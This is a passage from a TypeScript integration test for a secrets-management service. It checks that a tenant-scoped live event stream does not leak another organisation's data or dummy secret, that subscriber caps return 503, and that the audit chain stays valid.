    const scopedSse = createSseReader(scopedSseRes);
    try {
      const connected = await scopedSse.nextEvent();
      expect(connected.type).toBe('connected');

      // Mutate Org B (project + secret) AND global system state — NONE of these may reach Org A's stream!
      const orgBProj = (
        await readJson<{ project: Project }>(
          await adminSession.request('/api/v1/projects', {
            method: 'POST',
            body: { organizationId: orgB.id, name: 'Org B Secret Project', slug: 'org-b-proj' },
          }),
        )
      ).project;
      const orgBSec = await adminSession.request('/api/v1/secrets', {
        method: 'POST',
        body: {
          projectId: orgBProj.id,
          environment: 'prod',
          name: 'Org B Private Key',
          alias: 'org-b-private-key',
          provider: 'openai',
          authType: 'bearer',
          payload: { type: 'bearer', token: 'sk-org-b-super-secret-value-111' },
          allowedHosts: ['api.openai.com'],
        },
      });
      expect(orgBSec.status).toBe(201);

      const sysUpdate = await adminSession.request('/api/v1/system', {
        method: 'PATCH',
        body: { defaultRateLimitRpm: 120 },
      });
      expect(sysUpdate.status).toBe(200);

      // Now mutate Org A — this MUST be the very next event delivered to Org A's stream!
      const orgAProj = (
        await readJson<{ project: Project }>(
          await adminSession.request('/api/v1/projects', {
            method: 'POST',
            body: { organizationId: orgA.id, name: 'Org A Visible Project', slug: 'org-a-proj' },
          }),
        )
      ).project;

      const nextScopedEvent = await scopedSse.nextEvent();
      expect(nextScopedEvent.type).toBe('project.changed');
      expect(nextScopedEvent.organizationId).toBe(orgA.id);
      expect(nextScopedEvent.projectId).toBe(orgAProj.id);
      expect(JSON.stringify(nextScopedEvent)).not.toContain(orgB.id);
      expect(JSON.stringify(nextScopedEvent)).not.toContain('sk-org-b-super-secret-value-111');
    } finally {
      scopedAbort.abort();
      await scopedSse.close();
    }
    expect(bundle.liveEvents.subscriberCount).toBe(0);

    // Also verify X-Keyveil-Operator-Token header works for /api/v1/events/stream
    const headerOpAbort = new AbortController();
    const headerOpRes = await bundle.app.request(
      new Request('http://localhost/api/v1/events/stream', {
        headers: { [KEYVEIL_HEADERS.OPERATOR_TOKEN]: scopedOpA.token },
        signal: headerOpAbort.signal,
      }),
    );
    expect(headerOpRes.status).toBe(200);
    const headerOpSse = createSseReader(headerOpRes);
    try {
      expect((await headerOpSse.nextEvent()).type).toBe('connected');
    } finally {
      headerOpAbort.abort();
      await headerOpSse.close();
    }

    // 4. Subscriber Capacity Cap (`503 TOO_MANY_SUBSCRIBERS`) and clean release on abort/closeAll
    const cappedBundle = createKeyveilApp({
      store,
      publicBaseUrl: 'http://localhost:4040',
      maxLiveSubscribers: 1,
      livePingIntervalMs: 60_000,
    });
    const capAbort1 = new AbortController();
    const capRes1 = await cappedBundle.app.request(
      new Request('http://localhost/api/v1/events/stream', {
        headers: { cookie: adminSession.cookie },
        signal: capAbort1.signal,
      }),
    );
    expect(capRes1.status).toBe(200);
    expect(cappedBundle.liveEvents.subscriberCount).toBe(1);
    const capReader1 = createSseReader(capRes1);

    const capRes2 = await cappedBundle.app.request('/api/v1/events/stream', {
      headers: { cookie: adminSession.cookie },
    });
    expect(capRes2.status).toBe(503);
    expect((await readJson(capRes2)).code).toBe('TOO_MANY_SUBSCRIBERS');

    capAbort1.abort();
    await capReader1.close();
    expect(cappedBundle.liveEvents.subscriberCount).toBe(0);

    // After disconnect, a new subscriber connects cleanly and `closeAll()` tears it down
    const capRes3 = await cappedBundle.app.request('/api/v1/events/stream', {
      headers: { cookie: adminSession.cookie },
    });
    expect(capRes3.status).toBe(200);
    expect(cappedBundle.liveEvents.subscriberCount).toBe(1);
    const capReader3 = createSseReader(capRes3);
    expect((await capReader3.nextEvent()).type).toBe('connected');
    cappedBundle.liveEvents.closeAll();
    expect(cappedBundle.liveEvents.subscriberCount).toBe(0);
    await capReader3.close();

    // Clean up temporary orgs
    expect((await adminSession.request(`/api/v1/organizations/${orgA.id}`, { method: 'DELETE' })).status).toBe(200);
    expect((await adminSession.request(`/api/v1/organizations/${orgB.id}`, { method: 'DELETE' })).status).toBe(200);

    // Final audit chain check remains 100% valid
    const finalChain = await readJson<AuditChainVerification>(
      await adminSession.request('/api/v1/audit/verify'),
    );
    expect(finalChain.valid).toBe(true);
    expect(finalChain.brokenAtSeq).toBeNull();
  });
});
